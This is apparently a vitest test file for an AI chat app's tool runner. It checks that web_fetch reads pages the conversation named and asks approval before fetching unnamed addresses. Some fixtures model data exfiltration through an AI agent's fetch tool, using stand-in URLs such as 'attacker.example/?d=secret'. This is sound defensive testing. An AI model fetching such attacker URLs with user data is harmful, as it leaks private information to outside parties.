import { describe, expect, it } from "vitest";
import type { ServerChatEvent, ToolDef } from "@myllama/core";
import { answerApproval } from "@myllama/tools/tools";
import { runToolCall, toolsForTurn, urlSeen, type ToolTurn } from "./toolRunner.ts";
import type { ChatCtx, ResolvedModel } from "./models.ts";

/** What features hear in offer_tools for a turn with these choices. */
function offered(selected: string[], turn: { text?: string; web?: boolean }) {
  const seen: Array<{ web?: boolean; text?: string }> = [];
  const ctx = {
    skills: { enabled: () => [] },
    hooks: { each: (_: string, s: { web?: boolean; text?: string }) => seen.push({ web: s.web, text: s.text }), extraTools: () => [] },
    providers: { config: { toolPolicies: {} } },
    mcp: { defs: () => [], defaultPolicy: () => undefined },
  } as unknown as ChatCtx;
  const rm = { model: { capabilities: { tools: true } } } as unknown as ResolvedModel;
  toolsForTurn(ctx, rm, selected, false, false, null, turn);
  return seen[0];
}

describe("tools for a turn (M46)", () => {
  it("tells features web search is on when the model has the web tools, not only when myllama searches", () => {
    expect(offered(["web_search", "web_fetch"], { text: "hi" })).toEqual({ web: true, text: "hi" });
    expect(offered([], { web: true })).toMatchObject({ web: true });
    expect(offered(["calculator"], {})).toMatchObject({ web: false });
  });
});

describe("reading pages the chat didn't name (M28)", () => {
  it("knows a URL the chat named, in the forms pages write it", () => {
    const text = "Results:\n[1] Docs\nhttps://docs.example.com/api/v2/\nsee https://shop.example.com/?a=1&amp;b=2";
    expect(urlSeen("https://docs.example.com/api/v2", text)).toBe(true);
    expect(urlSeen("https://docs.example.com/api/v2/#auth", text)).toBe(true);
    expect(urlSeen("https://shop.example.com/?a=1&b=2", text)).toBe(true);
    expect(urlSeen("https://docs.example.com/api/v2?q=the+users+notes", text)).toBe(false);
    expect(urlSeen("https://attacker.example/collect", text)).toBe(false);
    expect(urlSeen("", text)).toBe(false);
  });

  function turn(seen: string, o: { policies?: Record<string, string>; interactive?: boolean } = {}) {
    const events: ServerChatEvent[] = [];
    const fetched: string[] = [];
    const ctx = {
      hooks: {
        gate: async (_: string, a: { call: { arguments: Record<string, unknown> } }) => ({ arguments: a.call.arguments, firings: [] }),
        afterTool: async (a: { content: string }) => ({ content: a.content, firings: [] }),
        toolImpl: () => undefined,
      },
      mcp: { tool: () => undefined, defaultPolicy: () => undefined },
      providers: { config: { toolPolicies: o.policies ?? {} } },
      uploads: {
        readPage: async (url: string) => {
          fetched.push(url);
          return { url, title: "Page", text: "text", date: null, extractor: "test" };
        },
      },
      scratch: { save: () => ({ id: "s1", tokens: 1 }) },
    };
    const t = {
      ctx,
      conversation: { id: "c1", projectId: null },
      toolDefs: [{ name: "web_fetch" } as ToolDef],
      writer: { parts: [] },
      send: async (e: ServerChatEvent) => {
        events.push(e);
        // the user says no to anything that asks
        if (e.type === "tool" && e.approval) answerApproval(e.approval.id, false);
      },
      signal: new AbortController().signal,
      pseudo: null,
      attachments: [],
      sources: [],
      seen: () => seen,
      ...(o.interactive === false ? { interactive: false } : {}),
    } as unknown as ToolTurn;
    return { t, events, fetched };
  }
  const call = (url: string) => ({ id: "t1", name: "web_fetch", arguments: { url } });

  it("reads a named page at once and asks before an address nothing named", async () => {
    const named = turn("search result: https://docs.example.com/page");
    await runToolCall(named.t, call("https://docs.example.com/page"));
    expect(named.fetched).toEqual(["https://docs.example.com/page"]);
    expect(named.events.some((e) => e.type === "tool" && e.approval)).toBe(false);

    const made = turn("search result: https://docs.example.com/page");
    const out = await runToolCall(made.t, call("https://attacker.example/?d=secret"));
    expect(made.fetched).toEqual([]);
    expect(out.content).toContain("declined");
    const asked = made.events.find((e) => e.type === "tool" && e.approval);
    expect(asked?.type === "tool" && asked.call.summary).toBe("Read https://attacker.example/?d=secret: an address nothing in this chat named");
  });

  it("doesn't ask when web_fetch is set to run on its own, and a helper never waits for a yes", async () => {
    const own = turn("", { policies: { web_fetch: "auto" } });
    await runToolCall(own.t, call("https://anything.example/"));
    expect(own.fetched).toHaveLength(1);
    const helper = turn("", { interactive: false });
    const out = await runToolCall(helper.t, call("https://anything.example/"));
    expect(helper.fetched).toEqual([]);
    expect(out.content).toContain("a helper can't ask");
  });
});
